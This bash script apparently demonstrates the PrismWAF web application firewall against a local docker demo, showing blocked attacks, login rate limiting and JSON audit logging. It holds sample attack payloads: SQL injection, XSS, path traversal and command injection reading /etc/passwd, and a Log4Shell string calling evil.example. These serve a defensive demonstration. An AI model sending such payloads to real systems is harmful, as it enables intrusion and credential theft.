#!/usr/bin/env bash
# Sends normal requests and attacks to the PrismWAF demo and shows what
# happens. Start the demo first:
#
#   docker compose -f examples/demo/compose.yaml up --build -d
#   ./examples/demo/demo.sh [URL]       # default http://localhost:8080
#
# DEMO_PAUSE sets the pause between steps in seconds (default 1).
# The login limit counts for a minute, so a second run within a minute
# gets 429 from the first login on.
set -euo pipefail

URL=${1:-http://localhost:8080}
PAUSE=${DEMO_PAUSE:-1}
COMPOSE_FILE=$(dirname "$0")/compose.yaml

bold=$'\e[1m' green=$'\e[32m' red=$'\e[31m' yellow=$'\e[33m' dim=$'\e[2m' reset=$'\e[0m'

# Wait until PrismWAF answers, e.g. right after "docker compose up".
for _ in $(seq 60); do
	curl -so /dev/null "$URL/" && break
	sleep 1
done

title() { printf '\n%s# %s%s\n' "$bold" "$1" "$reset"; sleep "$PAUSE"; }

# show ARGS...: prints a curl command that can be copied into a shell.
show() {
	local out='$ curl' a
	for a in "$@"; do
		if [[ $a =~ ^[A-Za-z0-9_./:=-]+$ ]]; then
			out+=" $a"
		elif [[ $a != *\'* ]]; then
			out+=" '$a'"
		else
			out+=" \"$a\""
		fi
	done
	printf '%s%s%s\n' "$dim" "$out" "$reset"
}

# request DESCRIPTION CURL-ARGS...: prints the command, the status and the
# first line of the answer.
request() {
	local desc=$1 out code color
	shift
	show "$@"
	out=$(curl -s -w '\n%{http_code}' "$@")
	code=${out##*$'\n'}
	out=${out%$'\n'*}
	case $code in
	2*) color=$green ;;
	429) color=$yellow ;;
	*) color=$red ;;
	esac
	printf '  %s%s%s  %s  %s%s%s\n' "$color" "$code" "$reset" "$desc" "$dim" "$(head -n1 <<<"$out")" "$reset"
	sleep "$PAUSE"
}

title "A normal search reaches the application"
request "search" "$URL/search?q=shoes"

title "SQL injection is blocked with 403 Forbidden"
sqli="$URL/search?q=shoes'+OR+'1'='1"
show -i "$sqli"
curl -si "$sqli" | tr -d '\r' | grep -v '^Date:' | sed 's/^/  /'
sleep "$PAUSE"
sleep "$PAUSE"

title "Other attacks are blocked too"
request "SQL injection (UNION)" "$URL/items?id=1+UNION+SELECT+password+FROM+users"
request "SQL injection in JSON" -X POST -H 'Content-Type: application/json' -d '{"id":"1 UNION SELECT password FROM users"}' "$URL/api/items"
request "XSS" "$URL/search?q=<script>alert(1)</script>"
request "path traversal" "$URL/download?file=../../../../etc/passwd"
request "command injection" -X POST -d 'host=example.com;cat /etc/passwd' "$URL/ping"
request "Log4Shell" -H 'User-Agent: ${jndi:ldap://evil.example/a}' "$URL/"

title "Login attempts are rate limited: 5 per minute"
for i in 1 2 3 4 5 6 7; do
	PAUSE=0.3 request "login #$i" -X POST -d "user=alice&password=guess$i" "$URL/login"
done
sleep "$PAUSE"

title "Every block is written to the audit log as JSON"
printf '%s$ docker compose -f %s logs prismwaf%s\n' "$dim" "$COMPOSE_FILE" "$reset"
if event=$(docker compose -f "$COMPOSE_FILE" logs --no-log-prefix prismwaf 2>/dev/null | grep '"rule":{"id":"SQLI-001"' | tail -n1) && [[ -n $event ]]; then
	# Show the start of the event; the full line also has the match and the
	# request headers.
	printf '  %s...\n' "${event:0:300}"
else
	echo "  (run it next to the demo to see the events)"
fi
